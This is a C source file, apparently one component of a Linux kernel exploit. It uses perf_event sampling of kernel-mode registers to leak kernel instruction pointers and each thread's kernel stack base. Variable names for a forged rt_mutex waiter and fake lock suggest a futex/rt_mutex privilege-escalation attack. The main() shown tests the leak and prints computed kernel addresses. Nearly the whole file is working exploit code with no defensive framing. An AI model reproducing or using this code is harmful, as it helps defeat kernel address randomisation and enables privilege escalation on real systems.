#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdlib.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sched.h>
#include <linux/perf_event.h>
#define HW_PAGES 64
static uint64_t g_ips[512]; static int g_nips = 0;
static int g_perf_fd = -1;
static void *g_perf_ring = MAP_FAILED;
static volatile struct perf_event_mmap_page *g_perf_mp;
static unsigned char *g_perf_base;
static uint64_t g_perf_mask;
static uint64_t g_perf_tail;
static int perf_setup(int tid) {
  struct perf_event_attr a;
  int pgsz;
  memset(&a, 0, sizeof a);
  a.size = sizeof a;
  a.type = PERF_TYPE_SOFTWARE;
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 10000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
  a.sample_regs_intr = (1ULL << 31) | (1ULL << 32);
  a.exclude_kernel = 0;
  a.watermark = 1;
  a.wakeup_watermark = 1;
  g_perf_fd = (int)syscall(__NR_perf_event_open, &a, (pid_t)tid, -1, -1, 0);
  if (g_perf_fd < 0) return -1;
  pgsz = (int)sysconf(_SC_PAGESIZE);
  g_perf_ring = mmap(NULL, (size_t)(1+HW_PAGES)*pgsz, PROT_READ|PROT_WRITE, MAP_SHARED, g_perf_fd, 0);
  if (g_perf_ring == MAP_FAILED) return -1;
  g_perf_mp = (volatile struct perf_event_mmap_page *)g_perf_ring;
  g_perf_base = (unsigned char *)g_perf_ring + pgsz;
  g_perf_mask = (uint64_t)(HW_PAGES*pgsz - 1);
  g_perf_tail = 0;
  return 0;
}

/* 从 ring 里找 waiter_tid 的内核样本，返回 stack_base；失败返回 0 */
static uint64_t perf_stack_base(int tid) {
  uint64_t head;
  int rounds;
  int pgsz = (int)sysconf(_SC_PAGESIZE);
  int self_pid = (int)getpid();
  int dbg_total = 0, dbg_kern = 0;
  (void)pgsz;
  uint32_t dbg_tids[8]; int dbg_cnt[8]; int dbg_nt = 0;
  int found = 0; uint64_t found_sp = 0;
  if (g_perf_fd < 0) return 0;
  for (rounds = 0; rounds < 4000; rounds++) {
    uint64_t off, first;
    unsigned char rec[64];
    struct { uint32_t type; uint16_t misc; uint16_t size; } h;
    uint64_t ip, tidw, abi, sp;
    if ((rounds & 15) != 0) { continue; }
    __sync_synchronize();
    head = g_perf_mp->data_head;
    __sync_synchronize();
    while (g_perf_tail != head) {
      off = g_perf_tail & g_perf_mask;
      first = (uint64_t)(HW_PAGES*pgsz) - off;
      if (first > sizeof(rec)) first = sizeof(rec);
      memcpy(rec, g_perf_base + off, first);
      if (first < sizeof(rec)) memcpy(rec + first, g_perf_base, sizeof(rec) - first);
      memcpy(&h, rec, sizeof h);
      if (h.size < 8 || h.size > sizeof(rec)) break;
      if (h.type == PERF_RECORD_SAMPLE && h.size >= 48) {
        memcpy(&ip,  rec + 8, 8);
        memcpy(&tidw, rec + 16, 8);
        memcpy(&abi, rec + 24, 8);
        memcpy(&sp,  rec + 32, 8);
        /* tidw = (tid << 32) | pid —— 与参考一致 */
        if (abi == 2) {
          uint32_t lo = (uint32_t)(tidw & 0xFFFFFFFFu);
          int q;
          dbg_kern++;
          if (g_nips < 512 && sp >= 0xFFFFFF8000000000ULL) g_ips[g_nips++] = ip;
          for (q = 0; q < dbg_nt; q++) if (dbg_tids[q] == lo) { dbg_cnt[q]++; break; }
          if (q == dbg_nt && dbg_nt < 8) { dbg_tids[dbg_nt] = lo; dbg_cnt[dbg_nt] = 1; dbg_nt++; }
        }
        dbg_total++;
        if (abi == 2 && sp >= 0xFFFFFF8000000000ULL &&
            (uint32_t)(tidw & 0xFFFFFFFFu) == (uint32_t)self_pid &&
            (uint32_t)(tidw >> 32) == (uint32_t)tid) {
          if (!found_sp) found_sp = sp;              /* 第一个样本的 SP */
          if (g_nips < 512) g_ips[g_nips++] = ip;    /* ★ 收集所有 IP */
          found = 1;
        }
      }
      g_perf_tail += h.size;
      g_perf_mp->data_tail = g_perf_tail;
    }
  }
  { int q;
    printf("PERFDBG pid=%d want_tid=%d total=%d kern=%d n_tids=%d\n",
           self_pid, tid, dbg_total, dbg_kern, dbg_nt);
    for (q = 0; q < dbg_nt; q++)
      printf("PERFDBG   tid=%u count=%d\n", dbg_tids[q], dbg_cnt[q]);
    fflush(stdout);
  }
  return found ? (found_sp & ~0x3FFFULL) : 0;
}

static uint64_t g_W = 0;   /* perf 测出的 rt_mutex_waiter 绝对地址 */
static int g_bitshift = 0;   /* 补偿 bits 与 W-0x30 的偏差（word 计） */
static volatile int waiter_ready, owner_started, waiter_waiting, done_edeadlk, waiter_tid, owner_tid, forged, armed, waiter_sampled;
static int g_timeout_ms = 3000;
static int g_delay_us  = 0;
static uint64_t base, fake_lock, fake_w0;
static int sv[2];


static volatile uint64_t g_win=0;
static void *thr(void *x){ (void)x; if(perf_setup(0)!=0) return NULL; g_win = perf_stack_base((int)syscall(SYS_gettid)); return NULL; }
int main(void){
  if(perf_setup(0)!=0){ printf("perf setup fail\n"); return 1; }
  uint64_t m=perf_stack_base((int)getpid());
  pthread_t t1,t2;
  pthread_create(&t1,NULL,thr,NULL); pthread_join(t1,NULL); uint64_t b1=g_win;
  pthread_create(&t2,NULL,thr,NULL); pthread_join(t2,NULL); uint64_t b2=g_win;
  printf("mainbase=%#llx t1base=%#llx t2base=%#llx\n",(unsigned long long)m,(unsigned long long)b1,(unsigned long long)b2);
  printf("d1=%#llx d2=%#llx\n",(unsigned long long)(m-b1),(unsigned long long)(m-b2));
  printf("mainwin=%#llx t1win=%#llx t2win=%#llx\n",(unsigned long long)(m+0x3CB0),(unsigned long long)(b1+0x3CB0),(unsigned long long)(b2+0x3CB0));
  return 0;
}
